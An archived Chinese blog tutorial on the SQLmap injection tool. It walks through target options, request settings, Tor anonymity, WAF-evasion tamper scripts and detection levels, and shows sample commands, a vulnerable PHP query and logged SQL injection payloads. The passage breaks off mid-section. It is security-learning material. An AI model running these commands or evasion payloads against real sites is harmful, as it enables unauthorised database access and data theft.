---
title: SQLmap 使用手册
author: Tr0y
blog_name: Tr0y's Blog
blog_url: https://www.tr0y.wang/
source_url: https://www.tr0y.wang/2018/03/21/sqlmap-guide
published_at: '2018-03-21'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Tr0y
- Hexo
- Blog
- 博客
- 信息安全
- 工具
- Web
- 注入
summary: SQLmap 使用手册以及一些我使用 SQLmap 的经验。
license: 版权归原作者所有
content_hash: sha256:a32b76ab5532a6d5dad1b8aa5af6bc6a93023e17395cbe46a02a0424f920975f
---

> **原文标题**：SQLmap 使用手册
> **作者 / 博客**：Tr0y（[Tr0y's Blog](https://www.tr0y.wang/)）
> **原文链接**：<https://www.tr0y.wang/2018/03/21/sqlmap-guide>
> **发布日期**：2018-03-21 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

SQLmap 使用手册以及一些我使用 SQLmap 的经验。

# SQLmap 介绍

## 什么是 SQLmap

Sqlmap 是由 Python 写成的，开源的自动化 SQL 注入工具

## 特点

1. 完全支持 MySQL、Oracle、PostgreSQL、Microsoft SQL Server、Microsoft Access、IBM DB2、SQLite、Firebird、Sybase、SAP MaxDB、HSQLDB 和 Informix 等多种数据库管理系统。
2. 完全支持布尔型盲注、时间型盲注、基于错误信息的注入、联合查询注入和堆查询注入。
3. 在数据库证书、IP 地址、端口和数据库名等条件允许的情况下支持不通过 SQL 注入点而直接连接数据库。
4. 支持枚举用户、密码、哈希、权限、角色、数据库、数据表和列。
5. 支持自动识别密码哈希格式并通过字典破解密码哈希。
6. 支持完全地下载某个数据库中的某个表，也可以只下载某个表中的某几列，甚至只下载某一列中的部分数据，这完全取决于用户的选择。
7. 支持在数据库管理系统中搜索指定的数据库名、表名或列名
8. 当数据库管理系统是 MySQL、PostgreSQL 或 Microsoft SQL Server 时支持下载或上传文件。
9. 当数据库管理系统是 MySQL、PostgreSQL 或 Microsoft SQL Server 时支持执行任意命令并回现标准输出。

## 安装 Sqlmap

`git clone https://github.com/sqlmapproject/sqlmap.git`

# SQLmap 的各个阶段

## 准备阶段

### 输出

#### 输出级别(Output verbosity)

> 参数：-v

Sqlmap 的输出信息按从简到繁共分为 7 个级别（和葫芦娃一样多），依次为 0、1、2、3、4、5 和 6。使用参数 `-v <级别>` 来指定某个等级，如使用参数 `-v 6` 来指定输出级别为 6。默认输出级别为 1。各个输出级别的描述如下：

> 0：只显示 Python 的 tracebacks 信息、错误信息[ERROR]和关键信息[CRITICAL]；
> 1：同时显示普通信息[INFO]和警告信息[WARNING]；
> 2：同时显示调试信息[DEBUG]；
> 3：同时显示注入使用的攻击荷载；
> 4：同时显示 HTTP 请求；
> 5：同时显示 HTTP 响应头；
> 6：同时显示 HTTP 响应体。

### 指定目标

Sqlmap 运行时必须指定至少一个目标，支持一次指定多个目标。有以下几种指定目标的方式：

#### 直接连接数据库

> 参数：-d

使用参数 `-d` 直接连接数据库，该参数后跟一个表示数据库的字符串，该字符串有以下两种格式：

1. 当数据库管理系统是 MySQL、Oracle、Microsoft SQL Server 或 PostgreSQL 等时格式为：

```ruby
DBMS://USER:PASSWORD@DBMS_IP:DBMS_PORT/DATABASE_NAME
```

2. 当数据库管理系统是 SQLite、Microsoft Access 或 Firebird 等时格式为：

```ruby
DBMS://DATABASE_FILEPATH
```

注意：Sqlmap 连接 Mysql 使用的是 python-pymysql 库，需要安装

连上之后除了检测数据库后除了获取 Mysql 的版本号之外便什么都没有做。让 Sqlmap 做点什么需要用其他参数指定，这些参数后面会说。

#### 指定目标 URL

> 参数：`-u` 或 `--url`

使用参数 `-u` 或 `--url` 指定一个 URL 作为目标，该参数后跟一个表示 URL 的字符串，可以是 http 协议也可以是 https 协议，还可以指定端口，如：

`python sqlmap.py -u "http://192.168.56.102:8080/user.php?id=0"`

#### 从 Burp 或 WebScarab 的代理日志中解析目标

> 参数：-l

使用参数 `-l` 指定一个 Burp 或 WebScarab 的代理日志文件，Sqlmap 将从日志文件中解析出可能的攻击目标，并逐个尝试进行注入。该参数后跟一个表示日志文件的路径。

WebScarab 我没有用过，Burp 倒是常常会用。Burp 默认不记录日志，想要记录日志需要手动开启，设置方法如下图所示：

![设置方法](./images/01.webp)

设置方法

该日志文件不仅记录了 GET 参数，还记录了 cookie 和 POST 参数。现在使用如下命令让 Sqlmap 解析该日志文件，自动寻找目标，检测注入漏洞：

```vim
python sqlmap.py -l ../proxy.log
```

注意日志文件的路径要写正确。执行该命令时，每找到一个可能的攻击目标，Sqlmap 都会询问是否要检测该目标。，默认回答为`Y`，想要测试该目标，直接按回车键就行。

当日志较大时会有很多可能目标，虽然有询问机制但依旧麻烦，因为不能一路按回车而要进行判断。若是可以对日志进行过滤就好了！确实是可以的，参数为 `--scope` （后面会说

#### 从站点地图文件中解析目标

> 参数：-x

为便于搜索引擎收录，许多网站专门为搜索引擎生成了 xml 格式的站点地图，如[百度 Sitemap 支持 xml 格式](http://zhanzhang.baidu.com/college/courseinfo?id=267&page=2#h2_article_title16)。Sqlmap 可以直接解析 xml 格式的站点地图，从中提取攻击目标，对一个网站全方位无死角地进行注入检测，此时使用的参数是`-x`，如：

```vim
python sqlmap.py -x http://www.6eat.com/sitemap.xml
```

但执行该命令的结果却是：

```pgsql
[WARNING] no usable links found (with GET parameters)
```

没有找到有 GET 参数的可用链接。就我有限的经验而言，站点地图中的 URL 很少包含 GET 参数，POST 参数就更不用说了。所以 Sqlmap 的这一功能似乎有些鸡肋。

#### 从文本文件中解析目标

> 参数：-m

参数 `-u` 一次只能指定一个 URL，若有多个 URL 需要测试就显得很不方便，我们可用将多个 URL 以一行一个的格式保存在文本文件中，然后使用参数 `-m`，后跟该文本文件路径，让 Sqlmap 依次读取文件中的 URL 作为攻击目标。

如我们有文件 url.txt，内容为：

```bash
www.target1.com/vuln1.php?q=foobar
www.target2.com/vuln2.asp?id=1
www.target3.com/vuln3/id/1*123
```

然后可用使用如下命令让 Sqlmap 测试这些 URL 是否存在注入漏洞：

```vim
python sqlmap.py -m url.txt
```

同样,执行该命令时，Sqlmap 会很贴心地一个个询问：`do you want to test this URL?`

#### 从文件载入 HTTP 请求

> 参数：-r

可以将一个 HTTP 请求保存在文件中，然后使用参数 `-r` 加载该文件，Sqlmap 会解析该文件，从该文件分析目标并进行测试。

设有如下所示的 HTTP 请求保存在文件 get.txt 中：

```apache
GET /user.php?id=1 HTTP/1.1
Host: 192.168.56.101:8080
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:55.0) Gecko/20100101 Firefox/55.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-SG,en-US;q=0.7,en;q=0.3
Accept-Encoding: gzip, deflate
DNT: 1
Connection: close
Upgrade-Insecure-Requests: 1123456789
```

则使用如下命令让 Sqlmap 解析该文件，以该文件中 HTTP 请求目标为攻击目标进行测试：

```vim
python sqlmap.py -r get.txt
```

#### 将 Google 搜索结果作为攻击目标

> 参数：-g

Sqlmap 能自动获取 Google 搜索的前一百个结果，对其中有 GET 参数的 URL 进行注入测试。当然，所处的网络环境要能访问 Google 才行。下面是 Sqlmap 手册中`-g`参数的例子：

```lsl
python sqlmap.py -g "inurl:\".php?id=1\""
```

#### 从配置文件中载入攻击目标

> 参数：-c

使用参数 `-c` 指定一个配置文件（如：sqlmap.conf），Sqlmap 会解析该配置文件，按照该配置文件的配置执行动作。配置文件中可以指定攻击目标，实际上除了攻击目标外，配置文件还可以指定各种参数的值。

Sqlmap 的安装目录中有一个名为 sqlmap.conf 的文件，该文件是配置文件的模板，看看该文件内容，就能明白配置文件是什么意思了。

## 发起请求阶段

### 请求

HTTP 是一个复杂的协议。HTTP 请求有很多种方法（method），可以在不同位置（GET、POST、cookie 和 User-Agent 等）携带不同参数。往往只有在特定位置携带了特定参数以特定方法发起的请求才是合法有效的请求。Sqlmap 运行时除了需要指定目标，有时还需要指定 HTTP 请求的一些细节。下面这些参数都用于指定 HTTP 请求细节。

相关参数说明：

#### HTTP 方法

> 参数：`--method`

一般来说，Sqlmap 能自动判断出是使用 GET 方法还是 POST 方法，但在某些情况下需要的可能是 PUT 等很少见的方法，此时就需要用参数 `--method` 来指定方法。如：`--method=PUT`

#### POST 数据

> 参数：`--data`

该参数指定的数据会被作为 POST 数据提交，Sqlmap 也会检测该参数指定数据是否存在注入漏洞。如：

```stylus
python sqlmap.py -u "http://192.168.56.102:8080/user.php" --data="id=0&name=werner"
```

#### 指定分隔符

> 参数：`--param-del`

上一个例子中 `--data` 的数据 `id=0&name=werner` 其实由两个部分组成：`id=0` 和 `name=werner`，默认地以 `&` 作为分隔符。我们可以使用 `--param-del` 来指定分隔符，如：

```stylus
python sqlmap.py -u "http://192.168.56.102:8080/user.php" --data="id=0;name=werner" --param-del=";"
```

#### cookie

> 参数：`--cookie`、`--cookie-del`、`--drop-set-cookie` 和 `--load-cookies`

有两种情况会用到这些参数：

1. 要测试的页面只有在登录状态下才能访问，登录状态用 cookie 识别
2. 想要检测是否存在 cookie 注入

当 `--level` 设置为 2 或更高时，Sqlmap 会检测 cookie 是否存在注入漏洞，关于 `--level` 的更多信息见下文。

1. `--cookie` 和 `--cookie-del`
   在浏览器中登录目标网站后复制出维持登录状态的 cookie，用参数`--cookie`来指定这些 cookie，如：

   ```stylus
   python sqlmap.py -u "http://192.168.56.102:8080/user.php" --cookie "JSESSIONID=E5D6C8C81;NAME=werner;"
   ```

   与 POST 参数不同，cookie 默认的分隔符为 `;`，想要指定 cookie 中的分隔符，使用参数 `--cookie-del`。
2. `--drop-set-cookie`
   若 HTTP 响应头中有`Set-Cookie`，Sqlmap 会自动设置`Set-Cookie`设置的 cookie，并对这些 cookie 进行检测。
   若不想让 Sqlmap 这么做，添加参数`--drop-set-cookie`即可，这样，Sqlmap 会忽略`Set-Cookie`。
3. `--load-cookies`
   该参数用于从文件中载入 Netscape 或 wget 格式的 cookie。
   wget 可以保存和载入 cookie，示例如下：

   ```jboss-cli
   # Log in to the server.  This can be done only once.
   wget --save-cookies cookies.txt \
       --post-data 'user=foo&password=bar' \
       http://server.com/auth.php

   # Now grab the page or pages we care about.
   wget --load-cookies cookies.txt \
       -p http://server.com/interesting/article.php
   ```

#### User-Agent

> 参数：`--user-agent` 和`--random-agent`

默认情况下 Sqlmap 发送的 HTTP 请求中的 User-Agent 值为：

```apache
sqlmap/1.0-dev-xxxxxxx (http://sqlmap.org)
```

使用参数`--user-agent`可以指定一个 User-Agent 值。但正常的 User-Agent 值长什么样我们可能并不记得，所以有了参数`--random-agent`，使用该参数，Sqlmap 会从文件./txt/user-agents.txt 中随机地取一个 User-Agent。注意，在一次会话中只有使用同一个 User-Agent，并不是每发一个 HTTP 请求包，都随机一个 User-Agent。

用如下命令统计 user-agents.txt 行数：

`cat sqlmap/txt/user-agents.txt | wc -l`

结果为 4211，当然其中还包含空行、注释等，但总的来说该文件中存储的 User-Agent 也有 4 千多个。

当`--level`设置为 3 或更高时，Sqlmap 会检测 User-Agent 是否存在注入漏洞，关于`--level`的更多信息见下文。

#### Host

> 参数：`--host`

使用该参数可以手动指定 HTTP 头中的 Host 值。

当`--level`设置为 5 或更高时，Sqlmap 会检测 Host 是否存在注入漏洞，关于`--level`的更多信息见下文。

#### Referer

> 参数：`--referer`

使用该参数可以指定 HTTP 头中的 Referer 值。Sqlmap 发送的 HTTP 请求头部默认无 Referer 字段。

当`--level`设置为 3 或更高时，Sqlmap 会检测 Referer 是否存在注入漏洞，关于`--level`的更多信息见下文。

#### 额外的 HTTP 头

> 参数：`--headers`

使用该参数可以在 Sqlmap 发送的 HTTP 请求报文头部添加字段，若添加多个字段，用`n`分隔。如命令：

```stylus
python sqlmap.py -u "http://192.168.56.101:8080/" -v 5 --headers "X-A:A\nX-B: B"
```

发送的 HTTP 请求包为：

```http
GET / HTTP/1.1
X-B: B
Host: 192.168.56.101:8080
Accept-encoding: gzip,deflate
X-A: A
Accept: */*
User-agent: sqlmap/1.1.10#stable (http://sqlmap.org)
Connection: close
```

加参数 `-v 5` 是为了让 Sqlamp 输出发送的 HTTP 请求包，便于我们观察。

#### HTTP 请求之间添加延迟

> 参数：`--delay`

过于频繁地发送请求可能会被网站察觉或有其他不良后果。使用参数`--delay`来指定 HTTP 请求之间的延迟，单位为秒，类型是浮点数，如`--delay 1.5`表示延迟 1.5 秒。默认是没有延迟的。

#### 超时时间

> 参数：`--timeout`

超时时间默认为 30 秒，可以用参数`--timeout`指定超时时间，如`--timeout 44.5`表示设置超时时间为 44.5 秒。

#### 超时后最大重试次数

> 参数：`--retries`

超时后 Sqlmap 会进行重试，最大重试次数默认为 3，可以用参数`--retries`指定最大重试次数。

#### 避免错误请求过多而被屏蔽

> 参数：`--safe-url`、`--safe-post`、`--safe-req` 和`--safe-freq`

有时服务器检测到某个客户端错误请求过多会对其进行屏蔽，而 Sqlmap 的测试往往会产生大量错误请求，为避免被屏蔽，可以时不时的产生几个正常请求以迷惑服务器。有以下四个参数与这一机制有关：

- `--safe-url`: 隔一会就访问一下的安全 URL
- `--safe-post`: 访问安全 URL 时携带的 POST 数据
- `--safe-req`: 从文件中载入安全 HTTP 请求
- `--safe-freq`: 每次测试请求之后都会访问一下的安全 URL

这里所谓的安全 URL 是指访问会返回 200、没有任何报错的 URL。相应地，Sqlmap 也不会对安全 URL 进行任何注入测试。

#### 关闭 URL 编码

> 参数：`--skip-urlencode`

Sqlmap 默认会对 URL 进行 URL 编码，可以使用该参数关闭 URL 编码。

#### 绕过 CSRF 保护

> 参数：`--csrf-token` 和`--csrf-url`

现在有很多网站通过在表单中添加值为随机生成的 token 的隐藏字段来防止 CSRF 攻击，Sqlmap 会自动识别出这种保护方式并绕过。但自动识别有可能失效，此时就要用到这两个参数。

`--csrf-token`用于指定包含 token 的隐藏字段名，若这个字段名不是常见的防止 CSRF 攻击的字段名 Sqlmap 可能不能自动识别出，需要手动指定。如 Django 中该字段名为`csrfmiddlewaretoken`，明显与 CSRF 攻击有关。

`--csrf-url`用于从任意的 URL 中回收 token 值。若最初有漏洞的目标 URL 中没有包含 token 值而又要求在其他地址提取 token 值时该参数就很有用。

#### 在每次请求前执行特定 Python 代码

> 参数：`--eval`

直接看例子

```vim
python sqlmap.py -u "http://www.target.com/vuln.php?id=1&hash=c4ca4238a0b923820dcc509a6f75849b" --eval="import hashlib;hash=hashlib.md5(id).hexdigest()"
```

每次发送请求前，Sqlmap 都会依据 id 值重新计算 hash 值并更新 GET 请求中的 hash 值。

#### 随机化参数值

> 参数：`--randomize`

使用该参数，Sqlmap 会随机生成每次 HTTP 请求中参数的值，值的类型和长度依照于原始值。

#### 身份认证

> 参数：`--auth-type` 和`--auth-cred`

这些参数用于进行身份认证。`--auth-type`用于指定认证方式，支持以下三种身份认证方式：

Basic

Digest

NTLM

`--auth-cred`用于给出身份认证的凭证，格式是`username:password`。

如：

```stylus
python sqlmap.py -u "http://192.168.136.131/sqlmap/mysql/basic/get_int.php?id=1" --auth-type Basic --auth-cred "testuser:testpass"
```

#### 基于证书的身份认证

> 参数：`--auth-file`

若 Web 服务器要求客户端提供证书则可以使用此参数指定一个 PEM 格式的证书文件。我们知道 SSL 协议的客户端认证是可选的，实践中一般都只用服务器端提供自己的证书供客户端验证，很少要求客户端提供自己的证书。

#### 忽略 401

> 参数：`--ignore-401`

使用该参数忽略 401 错误（未认证）。

#### HTTP(S)代理

> 参数：`--proxy`、`--proxy-cred`、`--proxy-file` 和`--ignore-proxy`

使用参数`--proxy`来设置一个 HTTP(S)代理，格式是`http(s)://url:port`。若代理需要认证，使用参数`--proxy-cred`来提供认证凭证，格式是`username:password`。

使用参数`--proxy-file`指定一个存储着代理列表的文件，Sqlmap 会依次使用文件中的代理，当某个代理有任何连接问题时就会被弃用而换下一个代理。

使用参数`--ignore-proxy`忽略本地代理设置。

#### Tor 匿名网络

参数：`--tor`、`--tor-type`、`--tor-port` 和`--check-tor`

不管出于什么原因，如果想要保持匿名状态与其使用单个的 HTTP(S)代理，不如安装类似 Privoxy 这样的软件按照[Tor 的安装指导](https://www.torproject.org/docs/installguide.html.en)配置一个 Tor 客户端。设置好后使用参数`--tor`让 Sqlmap 自动设置使用 Tor 代理。

如果想要手动指定 Tor 的类型和端口可以使用参数`--tor-type`和`--tor-port`，如：

```brainfuck
--tor-type=SOCKS5 --tor-port 9050
```

如果要求高度的匿名性可以使用参数`--check-tor`，加上该参数后 Sqlmap 会确保所有流量都走 Tor 代理，若 Tor 代理失效，Sqlmap 会发出警告并退出。检测方法是访问[Are you using Tor?](https://check.torproject.org/)。

#### 用正则表达式过滤代理日志

> 参数：`--scope`

指定一个 Python 正则表达式对代理日志进行过滤，只测试符合正则表达式的目标，如：

```stylus
python sqlmap.py -l burp.log --scope="(www)?\.target\.(com|net|org)"
```

#### 强制使用 SSL

> 参数：`--force-ssl`

### 优化

#### 一键优化

> 参数：-o

添加此参数相当于同时添加下列三个优化参数：

- `--keep-alive`
- `--null-connection`
- `--threads=3` （如果没有设置一个好的值）

这些参数具体含义见后文。

#### HTTP 长连接

> 参数：`--keep-alive`

该参数让 Sqlmap 使用 HTTP 长连接。该参数与`--proxy`矛盾。

#### HTTP 空连接

> 参数：`--null-connection`

有一种特殊的 HTTP 请求类型可以直接获得 HTTP 响应的大小而不用获得 HTTP 响应体。显然这在布尔型盲注中可以节约很大的带宽。当然这一技术是需要服务器端支持的。该参数与`--text-only`矛盾。

#### HTTP 并发

> 参数：`--threads`

使用该参数指定 Sqlmap 可以达到的最大并发数。从性能和网站承受能力两方面考虑最大并发数不要超过 10。

## 注入阶段

### 检测注入点

#### 要测试的注入点

> 参数：`-p` 和`--skip`

默认情况下 Sqlmap 会测试所有 GET 参数和 POST 参数，当 level 大于等于 2 时会测试 cookie 参数，当 level 大于等于 3 时会测试 User-Agent 和 Referer。实际上还可以手动指定一个以逗号分隔的、要测试的参数列表，该列表中的参数不受 level 限制。这就是`-p`的作用。

举个例子，若想只测试 GET 参数`id`和 User-Agent，则可以这么写：

`-p "id,user-agent"`

如果不想测试某一参数则可以使用`--skip`。如设置了 level 为 5 但不想测试 User-Agent 和 Referer，则可以这么写：

`--level=5 --skip="user-agent,referer"`

有时会遇到伪静态网页。像动态网页会明目张胆地列出参数，如：

`/user.php?id=1`

显然参数是 id，值为 1。但若是伪静态网页则可能这样写：

`/user/1/`

将参数隐藏在 URL 中。通常情况下 Sqlmap 不会对这样的伪静态网页的参数做测试，因为 Sqlmap 无法判断哪个是参数。若想要对这样的伪静态进行测试，只需要加上`*`，告诉 Sqlmap 哪个是伪静态参数就行，剩下事的和 GET 参数没有什么区别。如：

`python sqlmap.py -u "http(s)://target.cc/user/1*/"`

#### 指定数据库管理系统

> 参数：`--dbms`

dbms 是`Database Management System`的缩写。默认情况下 Sqlmap 会自动检测网站使用的数据库管理系统，Sqlmap 支持以下这些数据库管理系统：

- MySQL
- Oracle
- PostgreSQL
- Microsoft SQL Server
- Microsoft Access
- Firebird
- SQLite
- Sybase
- SAP MaxDB
- DB2

如果 Sqlmap 自动检测失败或是不想让 Sqlmap 进行数据库指纹检测，可以使用参数`--dbms`手动指定数据库管理系统，如：`--dbms postgresql`。

对于 Mysql 和 Microsoft SQL Server 和要这样指定：

```jboss-cli
--dbms MySQL <version>
--dbms Microsoft SQL Server <version>
```

对于 MySQL 来说，是类似这样的：5.0。对于 Microsoft SQL Server 来说，是类似这样的：2005。

如果在添加`--dbms`参数的同时还添加了`--fingerprint`，Sqlmap 只会在指定的数据库管理系统内进行指纹识别。

只有在很确定时使用`--dbms`，否则还是让 Sqlmap 自动检测更好些。

#### 指定运行数据库管理系统的操作系统

> 参数：`--os`

默认情况下 Sqlmap 会自动检测运行数据库管理系统的操作系统，目前完全支持的操作系统有：

- Linux
- Windows

如果很确定可以使用参数`--os`指定运行数据库管理系统的操作系统。当然在只用很确定时才应该使用此参数，否则还是让 Sqlmap 自动检测更好些。

#### 生成无效参数值时强制使用大数

> 参数：`--invalid-bignum`

有时在注入测试时需要生成无效参数，一般情况下 Sqlmap 会取已有参数（如：id=13）的相反数（如：id=-13）作为无效参数。但若添加`--invalid-bignum`，Sqlmap 就会取大数（如：id=99999999）作为无效参数。

#### 生成无效参数值时强制使用逻辑操作符

> 参数：`--invalid-logical`

有时在注入测试时需要生成无效参数，一般情况下 Sqlmap 会取已有参数（如：id=13）的相反数（如：id=-13）作为无效参数。但若添加`--invalid-logical`，Sqlmap 就会使用逻辑操作符（如：id=13 AND 18=19）作为无效参数。

#### 生成无效参数值时强制使用字符串

> 参数：`--invalid-string`

有时在注入测试时需要生成无效参数，一般情况下 Sqlmap 会取已有参数（如：id=13）的相反数（如：id=-13）作为无效参数。但若添加`--invalid-logical`，Sqlmap 就会使用字符串（如：id=akewmc）作为无效参数。

#### 关闭 payload 转换

在检索结果时 Sqlmap 会将所有输入转换为字符串类型，若遇到空值（NULL）则将其替换为空白字符。
这样做是为了防止如连接空值和字符串之类的任何错误发生并可以简化数据检索过程。
但是有报告显示在老版本的 Mysql 中这样做会导致数据检索出现问题，因此添加了`--no-cast`来告诉 Sqlmap 不要这样做。

#### 关闭字符串编码

> 参数：`--no-escape`

有时 Sqlmap 会使用用单引号括起来的字符串值作为 payload，如`SELECT ‘foobar’`，默认地这些值会被编码，如上例将被编码为：
`SELECT CHAR(102)+CHAR(111)+CHAR(111)+CHAR(98)+CHAR(97)+CHAR(114))` 这样做既可以混淆视听让人一时难以洞察 payload 的内容又可以在后台服务器使用类似 magic_quote 或 mysql_real_escape_string 这样的转义函数的情况下字符串不受影响。当然在某些情况下需要关闭字符串编码，如为了缩减 payload 长度，用户可以使用`--no-escape`来关闭字符串编码。

#### 定制 payload

> 参数：`--prefix` 和`--suffix`

有时只有在 payload 后添加用户指定的后缀才能注入成功。另一种场景是用户已经知道查询语句怎么写的，此时可以直接指定 payload 的前缀和后缀来完成检测和注入。

一个有漏洞的源码示例如下：

```ini
query = "SELECT * FROM users WHERE id=('" . $\_GET['id'] . "') LIMIT 0, 1";
```

对这样的例子可以让 Sqlmap 自动检测边界范围也可以手动指出边界范围：

```stylus
python sqlmap.py -u "http://192.168.136.131/sqlmap/mysql/get_str_brackets.php?id=1" -p id --prefix "')" --suffix "AND ('abc'='abc"
```

最终 SQL 语句会变成：

```n1ql
SELECT * FROM users WHERE id=('1') <PAYLOAD> AND ('abc'='abc') LIMIT 0, 1
```

这个句子语法是正确的，payload 也能执行。

在简单的测试环境下 Sqlmap 不需要被提供定制的边界范围就能够自动检测并完成注入，但在真实世界中某些应用可能会很复杂如嵌套 JOIN 查询，此时就需要为 Sqlmap 指明边界范围。

#### 修改注入数据

> 参数：`--tamper`

除了用 CHAR() 编码字符串外 Sqlmap 没有对 payload 进行任何混淆。
该参数用于对 payload 进行混淆以绕过 IPS 或 WAF。
该参数后跟一个 tamper 脚本的名字。
若该 tamper 脚本位于 sqlmap 的安装目录的 tamper/目录中，就可以省略路径和后缀名，只写文件名。
多个 tamper 脚本之间用空格隔开。

在 tamper/目录中有许多可用的 tamper 脚本。tamper 脚本的作用是对 payload 进行混淆。
我们还可以自己写 tamper 脚本，这属于 Sqlmap 的高级用法，一个有效的 tamper 脚本如下所示：

```python
# 必须要导入的库
from lib.core.enums import PRIORITY
# 定义该 tamper 脚本的优先级
__priority__ = PRIORITY.NORMAL
def tamper(payload):
    '''此处是 tamper 的说明'''
    retVal = payload
    # 此处是用于修改 payload 的代码
    # 返回修改后的 payload
    return retVal
```

下面是一个示例，该示例的目标是 Mysql，假定大于号、空格和开头的 SELECT 是被禁止的：

```stylus
python sqlmap.py -u "http://192.168.56.101:8080/ScorePrj/?id=1" \
--tamper tamper/between.py,tamper/randomcase.py,tamper/space2comment.py -v 3
```

该示例部分输出如下：

```prolog
[12:55:52] [DEBUG] cleaning up configuration parameters
[12:55:52] [INFO] loading tamper script 'between'
[12:55:52] [INFO] loading tamper script 'randomcase'
[12:55:52] [INFO] loading tamper script 'space2comment'
[...]
[12:55:53] [INFO] testing for SQL injection on GET parameter 'id'
[12:55:53] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[12:55:53] [PAYLOAD] 1
[12:55:53] [PAYLOAD] 1)/**/aNd/**/8083=4737/**/aNd/**/(4754/**/BetwEen/**/4754/**/aNd/**/4754
[12:55:53] [PAYLOAD] 1)/**/anD/**/4962=4962/**/anD/**/(2361/**/BeTweEN/**/2361/**/anD/**/2361
[12:55:53] [PAYLOAD] 1/**/aNd/**/9754/**/BETwEEn/**/1206/**/aNd/**/1206
[12:55:53] [PAYLOAD] 1/**/AnD/**/4962/**/beTweEn/**/4962/**/AnD/**/4962
[12:55:53] [PAYLOAD] 1/**/aND/**/2741/**/BetWeEn/**/9323/**/aND/**/9323--/**/Ihsa
[12:55:53] [PAYLOAD] 1/**/anD/**/4962/**/BetweEN/**/4962/**/anD/**/4962--/**/wVUI
[12:55:53] [PAYLOAD] 1')/**/anD/**/1694=6061/**/anD/**/('zLwu'='zLwu
[12:55:53] [PAYLOAD] 1')/**/ANd/**/4962=4962/**/ANd/**/('Dsfw'='Dsfw
[12:55:53] [PAYLOAD] 1'/**/aND/**/6307=8901/**/aND/**/'fKLn'='fKLn
[12:55:53] [PAYLOAD] 1'/**/aNd/**/4962=4962/**/aNd/**/'YFsp'='YFsp
[12:55:53] [PAYLOAD] 1%'/**/anD/**/3549=6854/**/anD/**/'%'='
[12:55:53] [PAYLOAD] 1%'/**/aND/**/4962=4962/**/aND/**/'%'='
[...]
[12:55:54] [PAYLOAD] 1)/**/uNIoN/**/alL/**/Select/**/nuLl--/**/NRtq
[12:55:54] [PAYLOAD] 1)/**/UnIOn/**/alL/**/sElEcT/**/nuLL,nuLL--/**/jalk
[12:55:54] [PAYLOAD] 1)/**/Union/**/aLl/**/seLeCt/**/nuLL,nuLL,nuLL--/**/ylpg
[...]
```

而若不加 tamper 脚本，上例的部分输出为：

```prolog
[...]
[13:00:12] [INFO] testing for SQL injection on GET parameter 'id'
[13:00:12] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[13:00:12] [PAYLOAD] 1) AND 9902=5632 AND (5820=5820
[13:00:12] [PAYLOAD] 1) AND 6711=6711 AND (7174=7174
[13:00:12] [PAYLOAD] 1 AND 7140=6136
[13:00:12] [PAYLOAD] 1 AND 6711=6711
[13:00:12] [PAYLOAD] 1 AND 1693=7532-- oqcR
[13:00:12] [PAYLOAD] 1 AND 6711=6711-- qAPJ
[13:00:12] [PAYLOAD] 1') AND 6904=7395 AND ('xBlu'='xBlu
[13:00:12] [PAYLOAD] 1') AND 6711=6711 AND ('RgoX'='RgoX
[13:00:12] [PAYLOAD] 1' AND 6469=7302 AND 'maCj'='maCj
[13:00:12] [PAYLOAD] 1' AND 6711=6711 AND 'pSYg'='pSYg
[13:00:12] [PAYLOAD] 1%' AND 7516=3605 AND '%'='
[13:00:12] [PAYLOAD] 1%' AND 6711=6711 AND '%'='
[...]
[13:00:12] [PAYLOAD] 1) UNION ALL SELECT NULL-- mUDh
[13:00:12] [PAYLOAD] 1) UNION ALL SELECT NULL,NULL-- QKId
[13:00:12] [PAYLOAD] 1) UNION ALL SELECT NULL,NULL,NULL-- iwvT
[...]
```

#### 检测级别

> 参数：`--level`

此参数用于指定检测级别，有 1~5 共 5 级。默认为 1，表示做最少的检测，相应的，5 级表示做最多的检测。
Sqlmap 使用的 payload 保存在目录 xml/payloads/中，是 xml 格式的，可以自己定制。节选一个 payload 如下所示：

```xml
<test>
    <title>AND boolean-based blind - WHERE or HAVING clause (Generic comment)</title>
    <stype>1</stype>
    <level>2</level>
    <risk>1</risk>
    <clause>1</clause>
    <where>1</where>
    <vector>AND [INFERENCE]</vector>
    <request>
        <payload>AND [RANDNUM]=[RANDNUM]</payload>
        <comment>[GENERIC_SQL_COMMENT]</comment>
    </request>
    <response>
        <comparison>AND [RANDNUM]=[RANDNUM1]</comparison>
    </response>
</test>
```

在上例中可以看到有 level 标签，其值为 2，该 payload 在检测级别大于等于 2 时被使用。
risk 标签的含义见后文。

检测级别不仅会影响 payload 的使用，还会影响注入点的检测，GET 和 POST 参数是一直会被检测的，
检测级别大于等于 2 时会检测 cookie 是否有注入，检测级别大于等于 3 时会检测 User-Agent 和 Referer 是否有注入。

若不是很清楚注入点在哪里可以设置一个比较高的检测级别。

强烈建议在向 Sqlmap 官方报告一个明确存在的注入漏洞检测不出来前先把检测级别调高试试。

#### 风险等级

> 参数：`--risk`

此参数用于指定风险等级，有 1~4 共 4 级。默认风险等级为 1，此等级在大多数情况下对测试目标无害。
风险等级 2 添加了基于时间的注入测试，等级 3 添加了 OR 测试。

若注入点是在 UPDATE 语句中，使用 OR 测试可能会修改整个表的数据，这显然不是攻击者想要看到的。
因此用户需要能控制风险等级避开有潜在风险的 payload。

#### 页面对比

> 参数：`--string`、`--not-string`、`--regexp`

默认情况下在布尔型注入中 Sqlmap 通过比较返回页面内容来判断 True 或 False。
但有时页面每次刷新都会不同，如页面中有动态广告。Sqlmap 会尽力判断出页面中动态的部分来，但并不总能成功。
用户可以用参数`--string`指出代表 True 的页面会包含而代表 False 的页面不会包含的字符串以供 Sqlmap 判断 True 或 False，
若这样的字符串是变动的还可以用参数`--regexp`指定一个正则表达式去匹配这样的字符串。
或者用参数`--not-string`指出代表 False 的页面会包含而代表 True 的页面不会包含的字符串。

> 参数：`--code`

或者更简单地，若是用户知道代表 True 的页面 HTTP 状态码为 200 而代表 False 的页面 HTTP 状态码不为 200 比如是 401，
可以用`--code`参数告诉告诉 Sqlmap 这一信息，如`--code=200`。

> 参数：`--titles`

若是用户知道代表 True 的页面 title 和代表 False 的页面 title 不同，
